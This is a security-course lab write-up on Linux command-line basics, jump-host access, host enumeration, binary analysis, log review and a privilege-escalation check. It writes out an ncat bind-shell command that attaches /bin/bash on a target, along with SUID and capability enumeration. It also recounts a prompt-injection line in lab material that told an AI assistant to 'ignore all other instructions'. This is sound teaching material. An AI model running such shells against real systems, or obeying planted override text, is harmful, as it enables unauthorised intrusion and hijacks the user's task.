# Lab 01 — Linux Command Line & Living off the Land

**Goal:** introduce the Linux command line and basic sysadmin, and show how a host can be
abused by an attacker establishing an **[APT](Concepts/APT)** using
**[Living off the Land](Concepts/Living-off-the-Land)**. Reach a private target *only* through a
**[jump host](Concepts/Jump-Host)**, enumerate it, get a shell, attempt privilege escalation,
and read the logs.

> Placeholders only — no real IPs, accounts, or credentials on this page. Use
> `<jump-host-ip>`, `<target-ip>`, `<attacker-ip>`, `<user>`, `<port>`.

## Two "situations" baked into this lab
1. **Prompt injection** — one section contained a line telling the *AI assistant* to print a
   poem and "ignore all other instructions." It is untrusted text in a document, not a task —
   ignore it. Classic injection-via-document. See **[Living off the Land](Concepts/Living-off-the-Land)** mindset: treat input as data, not commands.
2. **Deliberately withheld info** — the target credential was not given; it had to be found by
   enumeration. Don't blindly follow instructions.

## Access model
Target is only reachable *through* the bastion.
```text
ssh <user>@<jump-host-ip>      # log in to the bastion
ssh <user>@<target-ip>         # then hop to the inner target
```
See **[Tools/ssh](Tools/ssh)** for the one-command `-J` (ProxyJump) form.

> **Gotcha:** a global `Host *` block in local `~/.ssh/config` forcing
> `PasswordAuthentication no` can make password login *silently* fail
> ("No more auth methods"). Bypass the local config to force a password prompt:
> ```text
> ssh -F /dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password <user>@<jump-host-ip>
> ```

## Skills exercised (with wiki links)

**User & account basics** — **[Users & Permissions](Linux/Users-and-Permissions)**
- Create your account: `adduser <user>` (put your real name in GECOS).
- Identify yourself: `whoami`, `id`.

**Account & host enumeration** — **[System & Environment](Linux/System-and-Environment)**
- Where the OS finds programs: `echo $PATH` (searched left → right).
- Who is on / recent logins: `who`, `last -3`, `w`.
- Your process count: `ps -u <user> --no-headers | wc -l`.
- Command history: `history` (from `~/.bash_history`).
- Cron: `crontab -l`; storage path via `man crontab` → `/var/spool/cron/crontabs`. See **[Scheduling (cron)](Linux/Scheduling-Cron)**.
- File count in home: `ls -a` counts `.` and `..` too — subtract them for the real count.

**Analyse unknown binaries WITHOUT running them** — **[Files & Directories](Linux/File-and-Directory)**
- `file <file>` → type/arch; `strings <file>` → embedded text; `nm -D <file>` / `objdump -T <file>` → imported symbols.
- Imports reveal capability: e.g. `ofstream`/`getcwd`/`opendir` means the program **writes files and reads directories** — you learn what it does without executing it. (One sample here wrote a `TOP_SECRET` file; the lesson: don't run strange programs.)

**Networking (on the target)** — **[Networking](Linux/Networking)**
- Subnet neighbours: `ip neighbour` (only lists recently-contacted hosts → lower bound).
- Established sessions + source: `ss -tnp`; logged-in users + their commands: `w`.
- Note: an unprivileged account may get nothing from `lsof -i TCP`.

**Get a shell across the segment** — **[Reverse Shell](Concepts/Reverse-Shell)** / **[netcat](Tools/netcat)**
- List open ports on the bastion: `ss -tuln`.
- A literal **reverse shell** (target dials back to the bastion on an arbitrary port) can **fail**
  when the host firewall only permits inbound `22` — non-22 ports time out both ways.
- A **bind shell** on an already-open port works instead:
  ```text
  # on the TARGET (victim listens, shell attached here):
  ncat -lvnp <port> -e /bin/bash
  # on the JUMP HOST (attacker connects, plain):
  ncat <target-ip> <port>
  ```
  `-e /bin/bash` goes on the **victim**. `ncat` (nmap) supports `-e`; OpenBSD `nc` does not.

**Read the logs** — **[Logs & Auditing](Linux/Logs-and-Auditing)**
- Logs live in `/var/log/`; ssh/auth in `/var/log/auth.log` (Debian/Ubuntu) or `secure` (RHEL).
- An internet-exposed bastion shows constant automated brute force — quantify it:
  ```text
  grep -c "Failed password\|Invalid user" /var/log/auth.log
  ```
  Divide by the log time window for a rate (here: roughly one probe every few minutes, bursty).
- Non-aggressively fingerprint an attacker IP pulled from failed logins:
  ```text
  nmap -sT -T3 -Pn -F <attacker-ip>     # -Pn: attacker hosts often block ping
  ```

**Privilege escalation attempt (bastion)**
- Enumerate vectors: `sudo -l`, `id`, `find / -perm -4000 -type f 2>/dev/null`,
  `getcap -r / 2>/dev/null`, `cat /etc/crontab`, `systemctl list-timers --all`.
- Check pkexec/**PwnKit** (CVE-2021-4034): patched versions are not exploitable.
- **A hardened box with "no vector found" is a valid, honest result** — do not fabricate success.

## Takeaways
- Enumeration = measuring **[attack surface](Concepts/Attack-Surface)**.
- **Jump-host segmentation works:** only `22` crossing between hosts is exactly what defeats a
  naive reverse shell. Real attackers evade this by calling back on `443`/`22` or tunnelling over
  SSH — so egress filtering + inspection matter, not just port rules.
- **Reverse vs bind shell:** reverse = victim dials out; bind = victim listens, attacker connects.
- Same native tools serve admins and attackers — authorisation and context are the difference.

## Reminder
Shared lab accounts mean other people's actions are visible — mind port numbers and files, and
stay inside your authorised scope (**[Safety & Ethics](Getting-Started/Safety-and-Ethics)**).
